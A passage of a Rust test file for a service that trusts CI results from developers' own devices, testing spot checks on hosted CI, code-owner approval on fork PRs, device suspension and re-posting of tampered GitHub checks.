    git(&w.work, &["checkout", "-q", "main"]);
    commit(&w.work, "CODEOWNERS", "* @carol\n");
    w.gh.set_permission(SLUG, "carol", "write");
    w.gh.review(SLUG, 1, "carol", "APPROVED");
    w.evaluate();
    assert_eq!(w.state(), "success", "{}", summary(&w));
}

// ---- I1: a spot check can't be escaped ------------------------------------------------------

/// The newest dispatched run ends as `how`.
fn hosted_ends(w: &World, how: &str) {
    let run = w.gh.dispatched(SLUG).last().unwrap().id;
    w.gh.finish_run(run, &[(UBUNTU, how, 5)]);
}

#[test]
fn closing_the_pr_does_not_end_a_spot_check() {
    let w = world_with(&spot_policy());
    w.submit_pass(&spot_policy());
    w.evaluate();
    w.gh.close_pr(SLUG, 1);
    hosted_ends(&w, "failure");
    // No webhook: the sweep finds it within the hour.
    for _ in 0..12 {
        w.pass_time(300);
        sweep(&w.app).unwrap();
        w.run_jobs();
    }
    assert!(w.suspended(&w.device));
}

#[test]
fn a_pick_stays_with_the_pr_until_a_check_finished() {
    let mut w = world_with(&spot_policy());
    w.submit_pass(&spot_policy());
    w.evaluate();
    // Nobody is drawn below, but a rate of 0 would turn spot checks off.
    let rarely = org_yml("enforce", 1, &linux_checks());
    for i in 0..12 {
        let sha = format!("{i:040}");
        let row = vals![&w.device.id, REPO, sha];
        let sql = "INSERT INTO trusted_results (device_id, repo, sha) VALUES ($1, $2, $3)";
        w.app.store.exec(sql, &row).unwrap();
    }
    w.publish(8, &rarely);
    let next = |w: &mut World, text: &str| {
        w.head = commit(&w.work, "a.txt", text);
        let run = w.run(&w.device, &w.head, 8, &rarely);
        w.submit(&w.device, &w.head, &run);
        w.evaluate();
        w.column("heads", "spot_check", &w.head)
    };
    for i in 0..3 {
        assert_eq!(next(&mut w, &format!("push {i}")), Some(1));
        // One that says nothing doesn't end it.
        hosted_ends(&w, "cancelled");
        w.evaluate();
    }
    next(&mut w, "last");
    hosted_ends(&w, "success");
    w.evaluate();
    assert_eq!(w.state(), "success");
    let open = "SELECT pr FROM spot_picks WHERE done_at IS NULL";
    assert!(w.app.store.query(open, &[]).unwrap().is_empty());
}

#[test]
fn an_owner_replaces_the_spot_check_of_a_fork() {
    let mut w = world_with(&spot_policy());
    git(&w.work, &["checkout", "-q", "main"]);
    commit(&w.work, "CODEOWNERS", "* @carol\n");
    git(&w.work, &["checkout", "-q", "-b", "theirs"]);
    w.head = commit(&w.work, "b.txt", "theirs");
    let pr = w.gh.open_pr(SLUG, "theirs", "mallory", true);
    w.submit_pass(&spot_policy());
    w.evaluate();
    assert_eq!(w.state(), "action_required");
    assert!(summary(&w).contains("picked for a spot check"));
    w.gh.set_permission(SLUG, "carol", "write");
    w.gh.review(SLUG, pr, "carol", "APPROVED");
    w.evaluate();
    assert_eq!(w.state(), "success", "{}", summary(&w));
    assert!(summary(&w).contains("A code owner approved it instead"));
    assert!(w.gh.dispatched(SLUG).is_empty());
}

#[test]
fn only_results_that_counted_make_a_device_known() {
    let w = world_with(&spot_policy());
    let mut failed = w.run(&w.device, &w.head, 7, &spot_policy());
    failed.result = RunResult::Failed;
    for _ in 0..12 {
        w.submit(&w.device, &w.head, &failed);
        w.evaluate();
    }
    let known = || {
        let rows = w.app.store.query("SELECT sha FROM trusted_results", &[]);
        rows.unwrap().len()
    };
    assert_eq!(known(), 0);
    for _ in 0..3 {
        w.submit_pass(&spot_policy());
        w.evaluate();
    }
    assert_eq!(known(), 1, "once for each commit");
}

/// Two PRs of one person, each green with another of their devices. Then hosted CI fails the first.
fn green_with_a_spare_device() -> (World, Device, String) {
    let mut w = world_with(&spot_policy());
    // Enrolled long before anything went wrong.
    let spare = w.device.another(&w.app);
    git(&w.work, &["checkout", "-q", "-b", "second"]);
    let second = commit(&w.work, "b.txt", "second");
    w.gh.open_pr(SLUG, "second", "alice", false);
    let first = std::mem::replace(&mut w.head, second.clone());
    let run = w.run(&spare, &second, 7, &spot_policy());
    w.submit(&spare, &second, &run);
    w.evaluate();
    hosted_ends(&w, "success");
    w.evaluate();
    assert_eq!(w.state(), "success");
    w.head = first;
    w.submit_pass(&spot_policy());
    w.evaluate();
    hosted_ends(&w, "failure");
    w.evaluate();
    assert!(w.suspended(&w.device));
    (w, spare, second)
}

#[test]
fn a_device_enrolled_before_the_suspension_stops_counting_too() {
    let (mut w, _, second) = green_with_a_spare_device();
    // Without a webhook and before any sweep.
    w.run_jobs();
    w.head = second;
    assert_eq!(w.state(), "failure");
    let said = summary(&w);
    assert!(said.contains("every device of the same person"), "{said}");
}

#[test]
fn a_new_result_of_the_spare_device_does_not_count_either() {
    let (mut w, spare, _) = green_with_a_spare_device();
    git(&w.work, &["checkout", "-q", "-b", "third"]);
    w.head = commit(&w.work, "c.txt", "third");
    w.gh.open_pr(SLUG, "third", "alice", false);
    let run = w.run(&spare, &w.head, 7, &spot_policy());
    w.submit(&spare, &w.head, &run);
    w.evaluate();
    assert_eq!(w.state(), "failure");
    // Another person's result does.
    let colleague = Device::new(&w.app);
    let run = w.run(&colleague, &w.head, 7, &spot_policy());
    w.submit(&colleague, &w.head, &run);
    w.evaluate();
    assert_eq!(
        w.state(),
        "in_progress",
        "their result waits for its spot check"
    );
}

/// A person clicked something, or another program with the App's key wrote to the check.
#[test]
fn a_check_that_github_shows_differently_is_posted_again() {
    let w = world_with(&World::linux_only());
    w.submit_pass(&World::linux_only());
    w.evaluate();
    let id = w.checks_at(&w.head)[0].id;
    w.gh.set_check_conclusion(SLUG, id, "failure");
    w.evaluate();
    assert_eq!(w.state(), "success");
}
